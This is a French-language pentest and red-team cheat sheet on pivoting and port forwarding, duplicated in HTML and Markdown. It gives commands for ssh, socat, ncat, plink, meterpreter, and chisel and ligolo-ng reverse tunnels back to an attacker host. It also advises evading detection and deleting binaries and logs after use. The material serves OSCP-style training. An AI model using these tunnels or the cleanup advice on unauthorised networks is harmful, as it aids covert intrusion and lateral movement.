<h1>🔀 Pivoting & Port Forwarding – Guide Complet & Pédagogique</h1>
<p>Cette page détaille les techniques de pivoting et de port forwarding en pentest/red team, avec explications, cas d’usage, commandes, et un tableau comparatif des outils (ssh, socat, chisel, ncat, ligolo-ng, etc.).<br />
L’objectif est de t’aider à franchir les barrières réseau, rebondir sur des machines intermédiaires et accéder à des ressources internes.</p>
<hr />
<h2>📑 Table des matières</h2>
<ol>
<li><p>Introduction au pivoting</p>
</li>
<li><p>Port forwarding (local, remote, dynamic)</p>
</li>
<li><p>Outils de pivoting : tableau comparatif</p>
</li>
<li><p>Commandes et contextes d’usage</p>
</li>
<li><p>Astuces & bonnes pratiques</p>
</li>
<li><p>Ressources complémentaires</p>
</li>
</ol>
<hr />
<h2>1. Introduction au Pivoting</h2>
<p><strong>Pivoting</strong> consiste à utiliser une machine compromise comme point de rebond pour accéder à d’autres machines ou services sur un réseau interne non directement accessible.<br />
<strong>Port forwarding</strong> est une technique permettant de rediriger le trafic d’un port local/remote vers un service distant, facilitant le pivot.</p>
<hr />
<h2>2. Port Forwarding : Types et Exemples</h2>

Type | Description | Exemple de commande | Cas d’usage
-- | -- | -- | --
Local | Redirige un port local vers un port distant via le rebond | ssh -L 8080:10.10.10.2:80 user@pivot | Accès à un service interne
Remote | Expose un port distant sur la machine pivot vers ta machine | ssh -R 9000:localhost:9000 user@pivot | Publier un service local
Dynamic (SOCKS) | Crée un proxy SOCKS pour un pivot flexible | ssh -D 1080 user@pivot | Proxyfication, proxychains


<hr />
<h2>4. Commandes & Contextes d’usage</h2>
<h3>SSH – Local Port Forwarding</h3>
<pre><code class="language-bash">ssh -L 8080:10.10.10.2:80 user@pivot
</code></pre>
<p>Accède à un service web interne sur 10.10.10.2:80 via localhost:8080.</p>
<h3>SSH – Dynamic SOCKS Proxy</h3>
<pre><code class="language-bash">ssh -D 1080 user@pivot
</code></pre>
<p>Configure proxychains pour scanner/accéder à tout le réseau interne.</p>
<h3>Socat – Tunnel TCP</h3>
<pre><code class="language-bash">socat TCP-LISTEN:8081,fork TCP:10.10.10.3:21
</code></pre>
<p>Redirige le port local 8081 vers le port 21 d’une machine interne.</p>
<h3>Chisel – Tunnel reverse SOCKS</h3>
<p><strong>Serveur sur l’attaquant :</strong></p>
<pre><code class="language-bash">chisel server -p 8000 --reverse
</code></pre>
<p><strong>Client sur le pivot :</strong></p>
<pre><code class="language-bash">chisel client <attacker_ip>:8000 R:socks
</code></pre>
<p>Crée un proxy SOCKS sur la machine pivot accessible via l’attaquant.</p>
<h3>Ligolo-ng – Agent & Proxy</h3>
<p><strong>Sur l’attaquant :</strong></p>
<pre><code class="language-bash">ligolo-ng proxy -l 9999
</code></pre>
<p><strong>Sur le pivot :</strong></p>
<pre><code class="language-bash">ligolo-ng agent -connect <attacker_ip>:9999
</code></pre>
<p>Permet de proxyfier tout le trafic via le pivot (compatible proxychains).</p>
<h3>Ncat – Relais TCP simple</h3>
<pre><code class="language-bash">ncat -l 2222 --sh-exec "ncat 10.10.10.4 3389"
</code></pre>
<p>Redirige le port local 2222 vers le port RDP 3389 d’une machine interne.</p>
<h3>Plink – Port forwarding Windows</h3>
<pre><code class="language-powershell">plink.exe -L 8080:10.10.10.2:80 -ssh user@pivot
</code></pre>
<p>Tunnel SSH sur Windows pour accéder à un service interne.</p>
<hr />
<h2>5. Astuces & Bonnes pratiques</h2>
<ul>
<li><p><strong>Proxychains</strong> : Utilise proxychains avec SOCKS pour scanner le réseau interne via le pivot.</p>
</li>
<li><p><strong>Automatisation</strong> : Scripts pour déployer agents (ligolo-ng, chisel) sur plusieurs pivots.</p>
</li>
<li><p><strong>Sécurité</strong> : Privilégie les outils chiffrés (SSH, chisel, ligolo-ng) pour éviter la détection.</p>
</li>
<li><p><strong>Détection</strong> : Attention aux logs SSH et aux IDS/EDR sur les pivots.</p>
</li>
<li><p><strong>Nettoyage</strong> : Supprime les binaires et logs après usage.</p>
</li>
<li><p><strong>Pivot multi-niveaux</strong> : Enchaîne plusieurs tunnels pour traverser plusieurs segments réseau.</p>
</li>
</ul>
<hr />
<h2>6. Ressources complémentaires</h2>
<ul>
<li><p><a href="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Pivoting%20and%20Port%20Forwarding">PayloadAllTheThings – Pivoting</a></p>
</li>
<li><p><a href="https://github.com/nicoherbig/Ligolo-ng">Ligolo-ng</a></p>
</li>
<li><p><a href="https://github.com/jpillora/chisel">Chisel</a></p>
</li>
<li><p><a href="https://gtfobins.github.io/gtfobins/socat/">GTFOBins – socat</a></p>
</li>
<li><p><a href="https://book.hacktricks.xyz/pentesting/pivoting">HackTricks – Pivoting</a></p>
</li>
</ul>
<hr />
<p><em>Complète cette page avec tes propres cas d’usage, astuces et scripts pour adapter le pivoting à chaque environnement OSCP/Red Team !</em></p>
# 🔀 Pivoting & Port Forwarding – Guide Complet & Pédagogique

Cette page détaille les techniques de pivoting et de port forwarding en pentest/red team, avec explications, cas d’usage, commandes, et un tableau comparatif des outils (ssh, socat, chisel, ncat, ligolo-ng, etc.).  
L’objectif est de t’aider à franchir les barrières réseau, rebondir sur des machines intermédiaires et accéder à des ressources internes.

---

## 📑 Table des matières

1. Introduction au pivoting
2. Port forwarding (local, remote, dynamic)
3. Outils de pivoting : tableau comparatif
4. Commandes et contextes d’usage
5. Astuces & bonnes pratiques
6. Ressources complémentaires

---

## 1. Introduction au Pivoting

**Pivoting** consiste à utiliser une machine compromise comme point de rebond pour accéder à d’autres machines ou services sur un réseau interne non directement accessible.  
**Port forwarding** est une technique permettant de rediriger le trafic d’un port local/remote vers un service distant, facilitant le pivot.

---

## 2. Port Forwarding : Types et Exemples

| Type               | Description                                        | Exemple de commande                         | Cas d’usage                  |
|--------------------|----------------------------------------------------|---------------------------------------------|------------------------------|
| **Local**          | Redirige un port local vers un port distant via le rebond | `ssh -L 8080:10.10.10.2:80 user@pivot`      | Accès à un service interne   |
| **Remote**         | Expose un port distant sur la machine pivot vers ta machine | `ssh -R 9000:localhost:9000 user@pivot`     | Publier un service local     |
| **Dynamic (SOCKS)**| Crée un proxy SOCKS pour un pivot flexible         | `ssh -D 1080 user@pivot`                    | Proxyfication, proxychains   |

---

## 3. Tableau comparatif des outils de pivoting

| Outil        | Type(s) supporté(s)     | Avantages                         | Limites                         | Commande principale                       |
|--------------|-------------------------|------------------------------------|----------------------------------|-------------------------------------------|
| **SSH**      | Local, Remote, Dynamic  | Simple, natif, chiffré, stable     | Nécessite accès SSH              | `ssh -L`, `ssh -R`, `ssh -D`              |
| **Socat**    | TCP/UDP, bidirectionnel | Polyvalent, scripting, tunnels     | Moins intuitif, pas chiffré natif| `socat TCP-LISTEN:PORT,FORK TCP:TARGET:PORT`|
| **Chisel**   | Reverse tunnels, SOCKS  | Chiffré, cross-platform, facile    | Besoin du binaire sur cible      | `chisel server -p PORT`, `chisel client`  |
| **Ligolo-ng**| SOCKS, reverse proxy    | Chiffré, léger, multi-plateforme   | Binaire à déployer, config initiale| `ligolo-ng agent`, `ligolo-ng proxy`      |
| **Ncat**     | TCP relay, proxy        | Simple, scripting, natif           | Pas de chiffrement natif         | `ncat -l PORT --sh-exec "ncat HOST PORT"` |
| **Plink**    | Local/remote forwarding | Léger, Windows, SSH tunneling      | Nécessite SSH, Windows only      | `plink.exe -L PORT:TARGET:PORT -ssh user@pivot` |
| **Meterpreter**| Portfwd, socks, pivot | Intégré Metasploit, scripting      | Détecté par AV/EDR               | `portfwd add -l PORT -p PORT -r HOST`     |

---

## 4. Commandes & Contextes d’usage

### SSH – Local Port Forwarding
```bash
ssh -L 8080:10.10.10.2:80 user@pivot
```
Accède à un service web interne sur 10.10.10.2:80 via localhost:8080.

### SSH – Dynamic SOCKS Proxy
```bash
ssh -D 1080 user@pivot
```
Configure proxychains pour scanner/accéder à tout le réseau interne.

### Socat – Tunnel TCP
```bash
socat TCP-LISTEN:8081,fork TCP:10.10.10.3:21
```
Redirige le port local 8081 vers le port 21 d’une machine interne.

### Chisel – Tunnel reverse SOCKS
**Serveur sur l’attaquant :**
```bash
chisel server -p 8000 --reverse
```
**Client sur le pivot :**
```bash
chisel client <attacker_ip>:8000 R:socks
```
Crée un proxy SOCKS sur la machine pivot accessible via l’attaquant.

### Ligolo-ng – Agent & Proxy
**Sur l’attaquant :**
```bash
ligolo-ng proxy -l 9999
```
**Sur le pivot :**
```bash
ligolo-ng agent -connect <attacker_ip>:9999
```
Permet de proxyfier tout le trafic via le pivot (compatible proxychains).

### Ncat – Relais TCP simple
```bash
ncat -l 2222 --sh-exec "ncat 10.10.10.4 3389"
```
Redirige le port local 2222 vers le port RDP 3389 d’une machine interne.

### Plink – Port forwarding Windows
```powershell
plink.exe -L 8080:10.10.10.2:80 -ssh user@pivot
```
Tunnel SSH sur Windows pour accéder à un service interne.

---

## 5. Astuces & Bonnes pratiques

- **Proxychains** : Utilise proxychains avec SOCKS pour scanner le réseau interne via le pivot.
- **Automatisation** : Scripts pour déployer agents (ligolo-ng, chisel) sur plusieurs pivots.
- **Sécurité** : Privilégie les outils chiffrés (SSH, chisel, ligolo-ng) pour éviter la détection.
- **Détection** : Attention aux logs SSH et aux IDS/EDR sur les pivots.
- **Nettoyage** : Supprime les binaires et logs après usage.
- **Pivot multi-niveaux** : Enchaîne plusieurs tunnels pour traverser plusieurs segments réseau.

---

## 6. Ressources complémentaires

- [[PayloadAllTheThings – Pivoting](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Pivoting%20and%20Port%20Forwarding)](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Pivoting%20and%20Port%20Forwarding)
- [[Ligolo-ng](https://github.com/nicoherbig/Ligolo-ng)](https://github.com/nicoherbig/Ligolo-ng)
- [[Chisel](https://github.com/jpillora/chisel)](https://github.com/jpillora/chisel)
- [[GTFOBins – socat](https://gtfobins.github.io/gtfobins/socat/)](https://gtfobins.github.io/gtfobins/socat/)
- [[HackTricks – Pivoting](https://book.hacktricks.xyz/pentesting/pivoting)](https://book.hacktricks.xyz/pentesting/pivoting)

---

*Complète cette page avec tes propres cas d’usage, astuces et scripts pour adapter le pivoting à chaque environnement OSCP/Red Team !*